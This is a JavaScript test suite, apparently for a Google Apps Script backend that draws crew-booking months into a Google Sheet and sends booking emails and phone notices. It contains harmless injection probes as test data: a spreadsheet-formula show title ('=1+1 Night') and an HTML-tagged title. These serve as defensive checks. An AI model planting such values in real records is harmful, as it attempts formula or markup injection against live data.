  ok("v7.0: crew line carries (Intern), the two labelled call times and the gear note", crewCell && crewCell[1] === "Marcus ST (Intern) (Setup/1430-1830) (Strike/2200-0000) x2 HH");
  ok("v7.0: confirmed cell and text colours come from the app's Settings", crewCell && ss2.bg[crewCell[0]] === "#00ff00" && ss2.fc[crewCell[0]] === "#111111");
  db.jobs.s1.crew[0].st = "S"; post("tMember", [M]);
  const t2 = g("JAZZ NIGHT");
  const [r2, c2] = t2[0].split(",").map(Number);
  ok("v7.0: a person set to Soft on this show puts TBC on the manpower line (even if the day is Confirmed)", t2 && t2[1] === "JAZZ NIGHT (STU 1-3, 4)" && ss2.v[(r2 + 2) + "," + c2] === "1ST TBC" && ss2.fc[(r2 + 2) + "," + c2] === "#ff00ff" && ss2.bg[g("Marcus ST (Intern)")[0]] === "#ffff00");
  ok("v7.1: the faint venue background band comes from Settings (Theatre)", Object.keys(ss2.bg).some(x => ss2.bg[x] === "#123456"));
  db.jobs.s2 = { kind: "show", date: "2026-11-21", month: M, title: "NO CREW", start: "10:00", end: "11:00", venue: "LT1", manpower: [{ role: "ST", qty: 1 }], crew: [], crewUids: [] };
  post("tMember", [M]);
    ok("v7.0: a show with nobody booked is TBC on the manpower line", (() => { const n = g("NO CREW"); return !!n && ss2.v[(+n[0].split(",")[0] + 2) + "," + n[0].split(",")[1]] === "1ST TBC"; })());
  if (showSheets.filter(x => !x.hidden).length < 2) SHOWS.insertSheet("Another tab");
  db.settings.app.publishedMonths = []; ss2.hidden = false; post("tMember", [M]);
  ok("v7.0: a month that is not published yet has its Sheet tab hidden", ss2.hidden === true);
  db.settings.app.publishedMonths = [M]; post("tMember", [M]);
  ok("v7.0: ...and Publish shows the tab again", ss2.hidden === false);
  delete db.jobs.s1; delete db.jobs.s2; db.settings.app = { publishedMonths: [M, "2026-10", "2026-12"] }; db.avail[`m1_${M}`] = JSON.parse(keep);
  // the real script only writes from APP_START_MONTH (2027-01): Oct-Dec 26 and older tabs are never touched
  const before = showSheets.length;
  const realPost = (months) => new Function(...Object.keys(ctx), srcReal + "\nreturn { doPost };")(...Object.values(ctx)).doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: "tBoss", months }) } });
  realPost([M, "2026-12"]);
  ok("v7.0: the app never writes a tab for a month before Jan 27", showSheets.length === before);
  db.settings.app = { publishedMonths: [] }; realPost(["2027-01"]);
  ok("v7.1.1: Jan 27 while hidden: no tab is made", !showSheets.some(x => x.name === "Jan 27"));
  db.settings.app = { publishedMonths: [M, "2026-10", "2026-12", "2027-01"] };
  realPost(["2027-01"]);
  ok("v7.0: ...and does write Jan 27", showSheets.some(x => x.name === "Jan 27"));
}

// ---------- v7.0: phone notification to the booked person only ----------
{
  const pushPost = (notices) => new Function(...Object.keys(ctx), src.replace("PUSH_ENABLED: false", "PUSH_ENABLED: true") + "\nreturn { doPost };")(...Object.values(ctx))
    .doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: "tBoss", months: [M], notices }) } });
  db.avail[`m1_${M}`].conf = ["03", "05", "09"]; db.avail[`m1_${M}`].avail = ["03", "05", "09", "10"]; resave();
  db.prefs = { m1: { pushToken: "TOKEN-M1", pushAt: "x" } };
  scriptCache.clear(); fcmSent.length = 0;
  let r = pushPost([{ uid: "m1", month: M, day: 9, now: "C", t: 111 }]);
  ok("v7.0 push: the booked person's phone gets one message", r.ok && fcmSent.length === 1 && fcmSent[0].body.message.token === "TOKEN-M1" && /Confirmed/.test(fcmSent[0].body.message.data.body));
  ok("v7.0 push: it is sent with the script owner's sign-in to the project's FCM address", /\/v1\/projects\/starpac-audio\/messages:send$/.test(fcmSent[0].url) && fcmSent[0].auth === "Bearer t");
  r = pushPost([{ uid: "m1", month: M, day: 9, now: "C", t: 111 }]);
  ok("v7.0 push: the same notice sent again is not pushed twice", fcmSent.length === 1);
  fcmSent.length = 0; scriptCache.clear(); db.prefs = {};
  pushPost([{ uid: "m1", month: M, day: 9, now: "C", t: 112 }]);
  ok("v7.0 push: a person who never turned notifications on gets nothing", fcmSent.length === 0);
  db.prefs = { co: { pushToken: "TOKEN-CO" } };
  pushPost([{ uid: "co", month: M, day: 9, now: "C", t: 113 }]);
  ok("v7.0 push: a booker's own change is never pushed to themselves", fcmSent.length === 0);
  const off = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "C", t: 114 }]);
  ok("v7.0 push: nothing is sent while PUSH_ENABLED is false", off.ok && fcmSent.length === 0);
}

// ---------- v7.1.1: a hidden month is never drawn, emailed or sent to a phone, whatever the app asks ----------
{
  const both = (months, notices) => new Function(...Object.keys(ctx), src.replace("PUSH_ENABLED: false", "PUSH_ENABLED: true") + "\nreturn { doPost };")(...Object.values(ctx))
    .doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: "tBoss", months, notices }) } });
  if (showSheets.filter(x => !x.hidden).length < 2) SHOWS.insertSheet("Another tab");
  db.settings.availability = { emailOnBooking: true }; db.prefs = { m1: { pushToken: "TOKEN-M1" } };
  const n = [{ uid: "m1", month: M, day: 9, now: "C", t: 900 }];
  db.settings.app = { publishedMonths: [M] }; ss2.hidden = false; both([M]);
  const before = JSON.stringify(ss2.v), title = db.jobs.j2.title;
  db.settings.app = { publishedMonths: [] }; db.jobs.j2.title = "CHANGED WHILE HIDDEN";
  scriptCache.clear(); mails.length = 0; fcmSent.length = 0;
  let r = both([M], n);
  ok("v7.1.1: a hidden month: no email and no phone message", r.ok && !r.emails && mails.length === 0 && fcmSent.length === 0);
  ok("v7.1.1: ...its tab is hidden and not redrawn", ss2.hidden === true && !Object.values(ss2.v).includes("CHANGED WHILE HIDDEN"));
  ok("...and emptied, so a copy of the Sheet shows nothing of it", before.length > 50 && !Object.values(ss2.v).some(x => x !== "" && x !== null));
  db.settings.app = { publishedMonths: [M] }; r = both([M], []);
  ok("v7.1.1: Publish draws the whole month as it is now and shows the tab", ss2.hidden === false && Object.values(ss2.v).includes("CHANGED WHILE HIDDEN") && mails.length === 0);
  scriptCache.clear(); r = both([M], n);
  ok("v7.1.1: once published, a booking is emailed and sent to the phone as before", r.emails && r.emails.sent === 1 && mails.length === 1 && fcmSent.length === 1);
  // hidden while the request was waiting for its turn (the lock): the month is judged after the wait
  db.settings.app = { publishedMonths: [M] }; db.jobs.j2.title = "LATE";
  const lockCtx = { ...ctx, LockService: { getScriptLock: () => ({ waitLock() { db.settings.app = { publishedMonths: [] }; }, releaseLock() {} }) } };
  new Function(...Object.keys(lockCtx), src + "\nreturn { doPost };")(...Object.values(lockCtx)).doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: "tBoss", months: [M] }) } });
  ok("v7.1.1: hidden while a Publish was waiting its turn in the script: it is not drawn", ss2.hidden === true && !Object.values(ss2.v).includes("LATE"));
  db.jobs.j2.title = title;
}

// ---------- v7.3.2 ----------
{
  const real = (body) => new Function(...Object.keys(ctx), srcReal + "\nreturn { doPost };")(...Object.values(ctx)).doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: "tBoss", ...body }) } });
  // the team's own October to December 2026 tabs share their name with a month a hundred years later
  const old = SHOWS.getSheetByName("Oct 26") || SHOWS.insertSheet("Oct 26"); old.hidden = false; old.v = { "1,1": "the team's own tab" }; old.notes = {};
  db.settings.app = { publishedMonths: ["2126-10"] }; real({ months: ["2126-10", "2036-01", "2027-13", "2126-12"] });
  db.settings.app = { publishedMonths: [] }; real({ months: ["2126-10"] });
  ok("a month such as 2126-10 never touches the team's Oct 26 tab", old.hidden === false && old.v["1,1"] === "the team's own tab" && Object.keys(old.v).length === 1);
  // one bad record or show never stops a month, one failed month never stops the others
  db.settings.app = { publishedMonths: ["2027-02", "2027-03"] };
  db.avail["bad_2027-02"] = { uid: "bad", month: "2027-02", avail: "x", soft: 5, conf: { a: 1 }, updatedAt: "2026-10-01T00:00:00Z" };
  db.jobs.f1 = { kind: "show", date: "2027-02-06", month: "2027-02", title: "=1+1 Night", start: "14:00", end: "17:00", venue: "LT1", crew: [], crewUids: [] };
  db.jobs.f2 = { kind: "show", date: "2027-02-07", month: "2027-02", title: "Broken", start: "14:00", manpower: "nope", venue: "LT1", crew: 7, crewUids: [] };
  let r = real({ months: ["2027-02"] });
  const feb = SHOWS.getSheetByName("Feb 27");
  ok("a record with the wrong kind of data in it does not stop the month", r.ok && !r.failed && !!feb && Object.values(feb.v).some(x => /Night/.test(String(x))));
  ok("typed text is saved as text, day numbers as numbers", feb.formats.flat().includes("@") && feb.formats.flat().includes("0"));
  // the only visible tab
  showSheets.forEach(x => { x.hidden = x !== feb; });
  db.settings.app = { publishedMonths: [] }; real({ months: ["2027-02"] });
  const none = SHOWS.getSheetByName("Nothing published yet");
  ok("hiding the only visible tab puts a plain 'Nothing published yet' tab in its place", feb.hidden === true && !!none && !none.hidden);
  db.settings.app = { publishedMonths: ["2027-02"] }; real({ months: ["2027-02"] });
  ok("...which goes away again at Publish", !feb.hidden && none.hidden === true);
  const make = SHOWS.insertSheet; SHOWS.insertSheet = n => { if (n === "Mar 27") throw new Error("Service Spreadsheets failed"); return make(n); };
  db.settings.app = { publishedMonths: ["2027-02", "2027-03"] }; r = real({ months: ["2027-03", "2027-02"] }); SHOWS.insertSheet = make;
  ok("a month that can't be drawn is named in the reply and the others are drawn", r.ok && r.failed.join() === "2027-03" && r.months.join() === "2027-02");
  db.users.co.mustChangePassword = true; r = real({ months: ["2027-02"] });
  ok("someone who still has a temporary password is refused", r.ok === false && /own password/.test(r.error)); delete db.users.co.mustChangePassword;
  scriptCache.clear(); let last; for (let i = 0; i < 61; i++) last = real({ months: [] });
  ok("one person can't ask without end", last.ok === false && /Too many/.test(last.error)); scriptCache.clear();
}

// ---------- v7.3: one summary email per person at Publish ----------
{
  const m = "2035-05", say = (token, body, c) => new Function(...Object.keys(ctx), srcReal + "\nreturn { doPost };")(...Object.values({ ...ctx, ...(c || {}) })).doPost({ postData: { contents: JSON.stringify({ action: "summary", idToken: token, month: m, run: 1, ...body }) } });
  const users0 = db.users, who = (email, name) => ({ email, displayName: name, role: "Member", status: "active", perm: {} });
  db.users = { co: { email: "co@x.com", displayName: "Co", role: "Co-Admin", status: "active", perm: { avail: { book: true, publish: true, viewAll: true } } }, m1: who("one@x.com", "One"), m2: who("two@x.com", "Two"), m3: who("nologin@showbase.local", "Three"), m4: who("bad@x.com", "Four"), m5: who("five@x.com", "Five") };
  db.peopleCopy = {}; db.availMonths = {}; db.avail = {}; db.bookings = {}; ["m1", "m2", "m3", "m4"].forEach(u => { db.bookings[u + "_" + m] = { uid: u, month: m, soft: u === "m1" ? ["05"] : [], conf: ["07"], updatedAt: "2026-12-01T00:00:00Z" }; });
  db.avail["m5_" + m] = { uid: "m5", month: m, avail: ["09"], soft: [], conf: [], updatedAt: "2026-12-01T00:00:00Z" };
  db.jobs = { s1: { kind: "show", date: m + "-07", month: m, title: "Gala <Night>", start: "14:00", end: "23:00", venue: "Hall A", crew: [{ uid: "m1", role: "SE" }], crewUids: ["m1"] } };
  db.settings.app = { publishedMonths: [m] }; db.settings.availability = { emailOnBooking: true }; mails.length = 0; scriptCache.clear();
  ok("summary: a Member can't ask for it", say("tMember").ok === false && mails.length === 0);
  delete db.users.co.perm.avail.publish; scriptCache.clear();
  ok("summary: nor a Co-Admin who may not publish", say("tBoss").ok === false && mails.length === 0);
  db.users.co.perm.avail.publish = true; scriptCache.clear();
  db.settings.app = { publishedMonths: [] };
  ok("summary: nothing goes out for a hidden month", say("tBoss").ok === false && mails.length === 0); scriptCache.clear();
  db.settings.app = { publishedMonths: [m] }; db.settings.availability = { emailOnBooking: false };
  let r = say("tBoss"); ok("summary: nothing goes out while booking emails are off", r.ok && r.off === true && mails.length === 0); scriptCache.clear();
  db.settings.availability = { emailOnBooking: true };
  r = say("tBoss");
  const one = mails.find(x => x.to === "one@x.com") || {};
  ok("summary: one email each for the people booked, and only them", r.ok && r.sent === 2 && mails.map(x => x.to).sort().join() === "one@x.com,two@x.com");
  ok("summary: it lists all of the person's days, with the show as plain text", /\(2\)/.test(one.subject) && /Soft booked/.test(one.htmlBody) && /Confirmed: Gala &lt;Night&gt;/.test(one.htmlBody) && /Hall A/.test(one.htmlBody));
  ok("summary: an address Google refuses doesn't stop the others", r.left === 0 && r.more === false);
  r = say("tBoss"); ok("summary: pressed twice, nobody gets a second one", r.ok && r.sent === 0 && mails.length === 2); scriptCache.clear();
  r = say("tBoss", { run: 2 }); ok("summary: a new Publish sends a new one", r.sent === 2 && mails.length === 4); scriptCache.clear();
  r = say("tBoss", { run: 1 }); ok("summary: an old screen can't send the older one again", r.sent === 0 && mails.length === 4); scriptCache.clear();
  // the day's emails run out half-way
  let n = 1; const low = { MailApp: { getRemainingDailyQuota: () => n, sendEmail: x => { n--; mails.push(x); } } };
  mails.length = 0; r = say("tBoss", { run: 3 }, low);
  ok("summary: when the day's emails run out it says who is left", r.sent === 1 && r.left === 2 && r.more === false && r.names.join() === "Two,Four"); scriptCache.clear();
  r = say("tBoss", { run: 3 }); ok("summary: Send the rest reaches only those", r.sent === 1 && mails.map(x => x.to).join() === "one@x.com,two@x.com"); scriptCache.clear();
  // the last day of access
  db.users.co.accessUntil = "2026-01-01"; r = say("tBoss", { run: 4 });
  ok("a Co-Admin whose last day of access has passed is refused by the script", r.ok === false && /ended/.test(r.error)); scriptCache.clear();
  db.users.co.accessUntil = "2199-01-01"; ok("...and not before that day", say("tBoss", { run: 4 }).ok === true); scriptCache.clear();
  db.users = users0;
}

// ---------- v7.3.4 ----------
{
  const m = "2027-05", users0 = db.users, who = (email, name) => ({ email, displayName: name, role: "Member", status: "active", perm: editPerm });
  const run = (body, c, who = "tBoss") => new Function(...Object.keys(ctx), srcReal + "\nreturn { doPost };")(...Object.values({ ...ctx, ...(c || {}) })).doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: who, months: [], ...body }) } });
  const start = () => { db.users = { co: { email: "co@x.com", displayName: "Co", role: "Co-Admin", status: "active", perm: { avail: { book: true, publish: true, viewAll: true } } }, m1: who("one@x.com", "One"), m2: who("two@x.com", "Two"), m3: who("three@x.com", "Three") };
    db.peopleCopy = {}; db.availMonths = {}; db.bookingMonths = {}; db.avail = {}; db.bookings = {}; for (const u of ["m1", "m2", "m3"]) db.bookings[u + "_" + m] = { uid: u, month: m, name: u, soft: [], conf: ["07"], withdrawn: [], shows: {}, updatedAt: "2026-12-01T00:00:00Z", updatedBy: "co@x.com" };
    db.jobs = { s1: { kind: "show", date: m + "-07", month: m, title: "Gala", start: "14:00", end: "23:00", venue: "Hall A", crew: ["m1", "m2", "m3"].map(uid => ({ uid, role: "SE", st: "C" })), crewUids: ["m1", "m2", "m3"] } };
    db.settings.app = { publishedMonths: [m, "2027-06"] }; db.settings.availability = { emailOnBooking: true }; mails.length = 0; scriptCache.clear(); Object.keys(props).forEach(k => delete props[k]); };
  const note = (uid, t = 1) => ({ uid, month: m, day: 7, now: "C", t }), all = [note("m1"), note("m2"), note("m3")];
  const mail = f => ({ MailApp: { getRemainingDailyQuota: () => 100, sendEmail: x => { mails.push(x); f && f(x); } } });

  start(); let inner = null, r = run({ notices: all }, mail(x => { if (!inner) { inner = {}; inner = run({ notices: all }); } }));
  ok("the same notices asked for twice at the same moment: one email each", new Set(mails.map(x => x.to)).size === 3 && mails.length === 3 && r.emails.sent + inner.emails.sent === 3 && inner.emails.busy === 1 && r.emails.unsure + inner.emails.unsure === 0);
  start(); { const F1 = ctx.UrlFetchApp.fetch; let once = 0; const hick = { UrlFetchApp: { fetch: (u, o) => u.endsWith("/users/m2") && !once++ ? { getResponseCode: () => 503, getContentText: () => "" } : F1(u, o) } };
    const a = run({ notices: all }, hick), n1 = mails.length, b = run({ notices: all });
    ok("the database doesn't answer for one person: the others are emailed, the app is told to ask again, and then that one gets theirs once", n1 === 2 && a.emails.sent === 2 && a.emails.busy === 1 && a.emails.unsent === 0 && b.emails.sent === 1 && b.emails.repeat === 2 && mails.length === 3); }
  // one of two notices no longer holds, and then the list of shows can't be read: the other one waits, it is not given up
  start(); { db.bookings["m1_" + m].conf = ["07", "08"]; const F1 = ctx.UrlFetchApp.fetch, RD = Date; let late = 0, armed = false, n = 0;
    ctx.Date = class extends RD { static now() { return RD.now() + late; } constructor(...a) { a.length ? super(...a) : super(RD.now() + late); } };
    const a = run({ notices: [note("m1"), { ...note("m1"), day: 8 }] }, { UrlFetchApp: { fetch: (u, o) => { if (u.includes("/users/m1")) { late = 30000; db.bookings["m1_" + m].conf = ["07"]; armed = true; }
      return armed && u.includes(":runQuery") && /"jobs"/.test(o.payload) && !n++ ? { getResponseCode: () => 503, getContentText: () => "" } : F1(u, o); } } });
    delete ctx.Date;
    ok("one notice no longer holds and the shows can't be read: the app is told to ask again", n > 0 && mails.length === 0 && a.emails.busy === 2 && a.emails.unsent === 0); }
  // who only changes their own bookings
  start(); db.users.m1.perm = { avail: { edit: true } }; db.users.co2 = { email: "c2@x.com", displayName: "Co2", role: "Co-Admin", status: "active", perm: { avail: {} } };
  { const M7 = "2027-06", f = (tok, months) => run({ months }, null, tok);
    const a = f("tMember", [M7, m]); ok("a Member's own month is drawn, also when they asked for one they are not in first", a.ok && !(a.failed || []).length);
    db.bookings["m1_" + M7] = { ...db.bookings["m1_" + m], month: M7 }; const b = f("tMember", [m, M7]); ok("...one of theirs at a time, the other is asked for again", b.failed.join() === M7);
    scriptCache.clear(); let no = 0; for (let i = 0; i < 40; i++) { [...scriptCache.keys()].filter(k => /^ask_.*_\d+$/.test(k)).forEach(k => scriptCache.delete(k)); if (!f("tMember", [m]).ok) no++; } ok("a Member who asks all day long is stopped after 30 times in six hours", no === 10); }
  start(); { const mark = ["bk_m1", m, 7, "C", "t1"].join("|"); scriptCache.set(mark, "s" + (Date.now() - 60000)); const a = run({ notices: [note("m1")] }); scriptCache.set(mark, "s" + (Date.now() - 8 * 60000)); const b = run({ notices: [note("m1")] });
    ok("v7.3.4: asked again after a lost reply: first 'still being sent', so the app keeps the notice, later 'not sure', never forgotten", mails.length === 0 && a.emails.busy === 1 && a.emails.unsure === 0 && b.emails.busy === 0 && b.emails.unsure === 1); }
  start(); scriptCache.set(["bk_m1", m, 7, "C", "t1"].join("|"), "s" + (Date.now() - 20 * 60000)); r = run({ notices: all });
  ok("a run stopped in the middle of an email: not sent again, and the reply names the person", mails.map(x => x.to).join() === "two@x.com,three@x.com" && r.emails.unsure === 1 && r.emails.unsureNames.join() === "One");
  start(); r = run({ notices: all }, mail(() => { db.users.m2.status = "disabled"; db.users.m3.accessUntil = "2026-01-01"; }));
  ok("switched off or access ended while the emails go out: no email", mails.length === 1 && r.emails.sent === 1);
  start(); r = run({ notices: all }, mail(() => { db.settings.app = { publishedMonths: [] }; }));
  ok("hidden while the emails go out: the rest stop", mails.length === 1);
  start(); r = run({ notices: all }, mail(() => { db.settings.availability = { emailOnBooking: false }; }));
  ok("emails switched off while they go out: the rest stop", mails.length === 1);
  start(); r = run({ notices: all }, mail(x => { if (x.to === "two@x.com") { mails.pop(); throw new Error("Invalid email"); } }));
  ok("an email that was refused is named and can be asked for again", r.emails.sent === 2 && r.emails.unsentNames.join() === "Two" && run({ notices: all }).emails.sent === 1);
  start(); db.jobs.c1 = { kind: "maint", date: m + "-07", month: m, title: "PM", start: "09:00", end: "10:00", venue: "", crew: [{ uid: "m1", role: "ST", st: "S" }], crewUids: ["m1"] }; run({ notices: [note("m1")] });
  ok("a day with a confirmed show and a soft call: the email says which is which", /Gala[^;<]*Confirmed; PM[^;<]*Soft booked/.test(mails[0].htmlBody) && !/<\/b> - Confirmed:/.test(mails[0].htmlBody));
  start(); let asked = 0; const F0 = ctx.UrlFetchApp.fetch; r = run({ months: [m], notices: all }, { UrlFetchApp: { fetch: (u, o) => { if (u.endsWith(":runQuery") && /"jobs"/.test(o.payload)) asked++; return F0(u, o); } } });
  ok("the month's shows are read once, for the Sheet and the emails together", r.ok && r.emails.sent === 3 && asked === 1);

  // bookings by the database's own time
  const cellsIn = () => Object.values((SHOWS.getSheetByName("May 27") || { v: {} }).v);
  start(); db.bookingMonths[m] = { by: "chg", mark: "2026-12-28T10:00:00.000Z", rows: { x: { uid: "m1", month: m, soft: [], conf: [], withdrawn: [], shows: {}, updatedAt: "2026-12-01T00:00:00Z" } } };
  db.bookings["m1_" + m].chg = new Date("2026-12-28T10:05:00Z"); run({ months: [m] });
  ok("a booking saved from a phone whose clock is weeks behind still reaches the Sheet", cellsIn().includes("One SE"));
  db.bookings["m1_" + m].chg = new Date("2026-12-28T09:00:00Z"); run({ months: [m] });
  ok("...and only what is newer than the copy is asked for", !cellsIn().includes("One SE"));

  // people who can't book
  start(); db.bookings["m1_" + m].withdrawn = ["08"]; const sheets0 = showSheets.length; r = run({ months: [m, "2027-06"] }, null, "tMember");
  ok("a member's withdrawal redraws one month; another waits for the next request", r.ok && r.months.join() === m && r.failed.join() === "2027-06");
  delete db.bookings["m1_" + m]; const touched = SHOWS.getSheetByName("May 27"); touched.v = { "1,1": "as it was" }; r = run({ months: [m] }, null, "tMember");
  ok("...a month they have no booking in is not redrawn", r.ok && touched.v["1,1"] === "as it was");
  scriptCache.clear(); let last; for (let i = 0; i < 11; i++) last = run({ months: [m] }, null, "tMember");
  ok("...and they can ask ten times in ten minutes", last.ok === false && /Too many/.test(last.error)); scriptCache.clear();

  // the summary at Publish
  const sum = (o, c) => run({ action: "summary", month: m, run: 5, ...o }, c);
  start(); r = sum({}, mail(() => { db.settings.app = { publishedMonths: [] }; }));
  ok("summary: Hide on the way stops it, and says who is left", r.ok && r.hidden === true && r.sent === 1 && r.left === 2 && r.more === false && mails.length === 1);
  db.settings.app = { publishedMonths: [m] }; r = sum(); ok("summary: ...going on later reaches only the others", r.sent === 2 && mails.length === 3 && new Set(mails.map(x => x.to)).size === 3);
  start(); r = sum({}, mail(x => { if (x.to === "one@x.com") { mails.pop(); throw new Error("Invalid email"); } }));
  ok("summary: a refused address is named", r.sent === 2 && r.failed.join() === "One");
  r = sum(); ok("summary: ...not tried again by itself", r.sent === 0 && r.failed.join() === "One"); r = sum({ retry: true }); ok("summary: ...but it is when asked", r.sent === 1 && !r.failed && mails.length === 3);
  start(); const setProperty0 = {}; let died = false;
  try { sum({}, { MailApp: { getRemainingDailyQuota: () => { if (mails.length === 1 && !died) { died = true; } return 100; }, sendEmail: x => { mails.push(x); if (mails.length === 2) { const e = new Error("killed"); ctx.PropertiesService.dead = true; throw e; } } },
    PropertiesService: { getScriptProperties: () => ({ getProperty: k => k in props ? props[k] : null, setProperty: (k, v) => { if (ctx.PropertiesService.dead) throw new Error("run stopped"); props[k] = v; } }) } }); } catch (e) { /* stopped */ }
  delete ctx.PropertiesService.dead; const n0 = mails.length; r = sum();
  ok("summary: a run stopped in the middle of an email: that person is named, never emailed twice; the rest get theirs", n0 === 2 && r.sent === 1 && r.unsure.length === 1 && mails.length === 3 && new Set(mails.map(x => x.to)).size === 3);
  start(); props["summary_" + m] = JSON.stringify({ run: 5, done: ["m1"] }); r = sum(); ok("summary: a list begun by the script before still counts", r.sent === 2 && !mails.some(x => x.to === "one@x.com"));
  start(); for (let i = 0; i < 300; i++) { const id = "person" + String(i).padStart(22, "0"); db.users[id] = who(`p${i}@x.com`, "P" + i); db.bookings[id + "_" + m] = { uid: id, month: m, soft: [], conf: ["07"], withdrawn: [], shows: {}, updatedAt: "2026-12-01T00:00:00Z" }; }
  let times = 0; do { r = sum({}, mail()); times++; scriptCache.clear(); } while (r.more && times < 20);
  ok("summary: 300 people with long names of record: one each, and no part of the list too big to keep", mails.length === 303 && new Set(mails.map(x => x.to)).size === 303 && Object.values(props).every(v => v.length < 8000));
  // 43 addresses Google refuses: the true number, and Send the rest reaches every one of them
  const many = n => { start(); db.users = { co: db.users.co }; db.bookings = {}; for (let i = 0; i < n; i++) { const id = "person" + String(i).padStart(22, "0"); db.users[id] = who(`p${i}@x.com`, "P" + i); db.bookings[id + "_" + m] = { uid: id, month: m, soft: [], conf: ["07"], withdrawn: [], shows: {}, updatedAt: "2026-12-01T00:00:00Z" }; } };
  const refuse = { MailApp: { getRemainingDailyQuota: () => 1000, sendEmail: () => { throw new Error("Invalid email"); } } }, goOn = (o, c) => { let x, n = 0, all = 0; do { x = sum(o, c); all += x.sent || 0; scriptCache.clear(); } while (x.more && ++n < 10); return { ...x, all }; };
  many(43); r = goOn({}, refuse); ok("summary: 43 refused addresses are counted as 43, the names are a short list", r.failedCount === 43 && r.failed.length === 20);
  r = goOn({ retry: true, round: 77 }, mail()); ok("summary: trying them again reaches all 43, not only the first 40", r.all === 43 && !r.failedCount && new Set(mails.map(x => x.to)).size === 43 && mails.length === 43);
  many(43); goOn({}, refuse); let tries = 0; r = goOn({ retry: true, round: 78 }, { MailApp: { getRemainingDailyQuota: () => 1000, sendEmail: () => { tries++; throw new Error("Invalid email"); } } });
  ok("summary: ...each is tried once a time, and it ends when they are refused again", tries === 43 && r.failedCount === 43 && !r.more);
  r = goOn({ retry: true, round: 79 }, mail()); ok("summary: ...and a later try reaches them again", r.all === 43 && mails.length === 43);
  many(43); goOn({}, refuse); r = sum({ retry: true }, mail()); ok("summary: an app from before (no round) still gets the first 40", r.sent === 40 && r.failedCount === 3);
  // a booking that is only in the month's saved copy
  start(); db.bookingMonths[m] = { by: "chg", mark: new Date().toISOString(), rows: Object.fromEntries(["m1", "m2", "m3"].map(u => [u, { ...db.bookings[u + "_" + m] }])) }; delete db.bookings["m2_" + m];
  db.bookings["m3_" + m] = { ...db.bookings["m3_" + m], conf: ["09"], chg: new Date(0) };
  r = sum({}, mail()); ok("summary: someone whose booking was deleted gets no email from the saved copy", r.ok && !mails.some(x => x.to === "two@x.com") && mails.some(x => x.to === "one@x.com") && r.left === 0 && !r.failed);
  ok("summary: ...and the days in the email are the ones saved now", /9 May|May 09|09/.test((mails.find(x => x.to === "three@x.com") || {}).htmlBody.split("<li>")[1]) && !/May 07/.test((mails.find(x => x.to === "three@x.com") || {}).htmlBody));
  delete db.bookingMonths[m];
  db.users = users0; scriptCache.clear();
}

console.log(`\n${pass}/${pass + fail} shows Sheet checks passed`); process.exit(fail ? 1 : 0);
